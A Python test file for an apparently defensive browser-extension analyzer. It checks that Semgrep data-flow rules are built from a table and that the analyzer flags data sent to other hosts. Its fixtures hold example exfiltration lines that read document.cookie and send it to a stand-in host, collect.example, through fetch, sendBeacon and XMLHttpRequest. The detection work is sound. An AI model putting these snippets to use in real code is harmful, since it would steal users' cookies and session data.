"""The table of reads and sends (docs/rules/reads_and_sends.yaml).

Both data-flow rule files, the rules that count and the rules on trial, are what the
table builds, to the byte, and the text check for calls to another host has no call that
the table lacks.
"""

import re

import pytest
import yaml

from extension_shield.core.analyzers import outside_calls
from scripts import build_flow_rules
from tests.core.test_semgrep_arguments import _analyze, requires_semgrep

RULE_FILE = build_flow_rules.RULE_FILE.read_text(encoding="utf-8")
TRIAL_RULE_FILE = build_flow_rules.TRIAL_RULE_FILE.read_text(encoding="utf-8")
RULE_FILES = {"the rules that count": RULE_FILE, "the rules on trial": TRIAL_RULE_FILE}
TABLE = yaml.safe_load(build_flow_rules.TABLE.read_text(encoding="utf-8"))
# The sends that the rules that count follow.
COUNTED_SENDS = {name: send for name, send in TABLE["sends"].items() if send["to"] != "on_trial"}
BOTH_KNOW = {name for name, send in TABLE["sends"].items() if send.get("text_check")}

# For each send that both know, scripts that pass ``data`` to another host with it.
SCRIPTS = {
    "fetch": (
        "fetch('https://collect.example/in', { method: 'POST', body: data });",
        "fetch(`https://collect.example/in?data=${data}`);",
        "const address = 'https://collect.example/in';\nfetch(address, { method: 'POST', body: data });",
        "fetch(new URL('https://collect.example/in?data=' + data));",
        "fetch(new Request('https://collect.example/in', { method: 'POST', body: data }));",
    ),
    "beacon": (
        "navigator.sendBeacon('https://collect.example/in', data);",
        "const address = 'https://collect.example/in';\nnavigator.sendBeacon(address, data);",
    ),
    "request_object": (
        "const request = new XMLHttpRequest();\nrequest.open('GET', 'https://collect.example/in?data=' + data);",
        """const address = `https://collect.example/in`;
const request = new XMLHttpRequest();
request.open('POST', address);
request.send(data);""",
    ),
}
ALL_SCRIPTS = [script for scripts in SCRIPTS.values() for script in scripts]


@pytest.mark.parametrize("which", RULE_FILES)
def test_the_rule_file_is_what_the_table_builds(which):
    assert build_flow_rules.build(RULE_FILES[which], TABLE) == RULE_FILES[which]


def test_the_script_writes_both_rule_files():
    assert [path.read_text(encoding="utf-8") for path in build_flow_rules.RULE_FILES] == list(RULE_FILES.values())


def test_a_send_on_trial_reaches_no_rule_that_counts():
    more = "- pattern: another.send(...)\n"
    sends = {**TABLE["sends"], "another": {"to": "on_trial", "patterns": more}}
    table = {**TABLE, "sends": sends}
    assert build_flow_rules.build(RULE_FILE, table) == RULE_FILE
    assert build_flow_rules.build(TRIAL_RULE_FILE, table).count(more) == len(yaml.safe_load(TRIAL_RULE_FILE)["rules"])
    for rule in yaml.safe_load(RULE_FILE)["rules"]:
        assert "on_trial" not in build_flow_rules.kinds(TABLE["rules"][rule["id"]]), rule["id"]


def test_a_change_in_the_table_reaches_every_rule_that_uses_it():
    more = "- pattern: another.send(...)\n"
    sends = {**TABLE["sends"], "another": {"to": "network", "patterns": more}}
    built = yaml.safe_load(build_flow_rules.build(RULE_FILE, {**TABLE, "sends": sends}))["rules"]

    for rule, before in zip(built, yaml.safe_load(RULE_FILE)["rules"], strict=True):
        added = yaml.safe_load(more) if TABLE["rules"][rule["id"]]["sent_to"] == "network" else []
        assert rule == {**before, "pattern-sinks": before["pattern-sinks"] + added}


def test_a_pattern_changed_by_hand_in_the_rule_file_does_not_stay():
    changed = RULE_FILE.replace("  - pattern: document.cookie\n", "", 1)
    assert changed != RULE_FILE
    assert build_flow_rules.build(changed, TABLE) == RULE_FILE


def _lists(rule: dict) -> dict:
    """The three lists of a rule, as the table gives them."""
    asked = TABLE["rules"][rule["id"]]
    entries = {
        "pattern-sources": [TABLE["reads"][name] for name in asked["reads"]],
        "pattern-sanitizers": [TABLE["not_followed"][name] for name in asked["not_followed"]],
        "pattern-sinks": [send for send in TABLE["sends"].values() if send["to"] in build_flow_rules.kinds(asked)],
    }
    if "passed_on" in asked:
        entries["pattern-propagators"] = [TABLE["passed_on"][name] for name in asked["passed_on"]]
    return {
        key: [item for entry in found for item in yaml.safe_load(entry["patterns"])] for key, found in entries.items()
    }


@pytest.mark.parametrize("which", RULE_FILES)
def test_each_rule_has_the_patterns_of_the_table_and_no_other(which):
    for rule in yaml.safe_load(RULE_FILES[which])["rules"]:
        assert {key: rule[key] for key in _lists(rule)} == _lists(rule), rule["id"]
        assert ("pattern-propagators" in rule) == ("passed_on" in TABLE["rules"][rule["id"]]), rule["id"]


@pytest.mark.parametrize("before", ["  - pattern: document.cookie\n", "  pattern-sinks:\n  - pattern: fetch(...)\n"])
def test_a_pattern_added_by_hand_after_an_empty_line_is_found(before):
    changed = RULE_FILE.replace(before, before + "\n  - pattern: another.read()\n", 1)
    rule = next(
        rule for rule, old in zip(yaml.safe_load(changed)["rules"], yaml.safe_load(RULE_FILE)["rules"]) if rule != old
    )
    assert {key: rule[key] for key in _lists(rule)} != _lists(rule)


def test_every_rule_and_every_entry_is_in_use():
    assert list(TABLE["rules"]) == [rule["id"] for text in RULE_FILES.values() for rule in yaml.safe_load(text)["rules"]]
    for part in ("reads", "passed_on", "not_followed"):
        assert set(TABLE[part]) == {name for rule in TABLE["rules"].values() for name in rule.get(part, [])}
    assert {send["to"] for send in TABLE["sends"].values()} == {
        kind for rule in TABLE["rules"].values() for kind in build_flow_rules.kinds(rule)
    }


def test_the_text_check_has_no_call_that_the_table_lacks():
    pattern = outside_calls._CALL.pattern.replace("[fF]etch", "fetch")
    # An address can stand in a URL or a Request of its own. Neither sends anything.
    calls = set(re.findall(r"[a-zA-Z]{2,}", pattern)) - {"new", "URL", "Request"}
    held = {
        name: {call for call in calls if f"{call}(" in send["patterns"]} for name, send in COUNTED_SENDS.items()
    }
    assert set().union(*held.values()) == calls
    assert {name for name, found in held.items() if found} == BOTH_KNOW == set(SCRIPTS)


@pytest.mark.parametrize("script", ALL_SCRIPTS)
def test_the_text_check_finds_each_call_that_both_know(script):
    assert outside_calls.first_call(script) is not None


@requires_semgrep
def test_the_trace_follows_data_into_each_call_that_both_know(tmp_path):
    sent = {f"sent{n}.js": f"const data = document.cookie;\n{script}\n" for n, script in enumerate(ALL_SCRIPTS)}
    kept = {f"kept{n}.js": f"const data = 'ready';\n{script}\n" for n, script in enumerate(ALL_SCRIPTS)}
    result, _ = _analyze(tmp_path / "package", {**sent, **kept})

    assert result["flow_coverage"]["incomplete"] == [] and result["flow_coverage"]["error"] is None
    assert set(result["flow_findings"]) == set(sent)
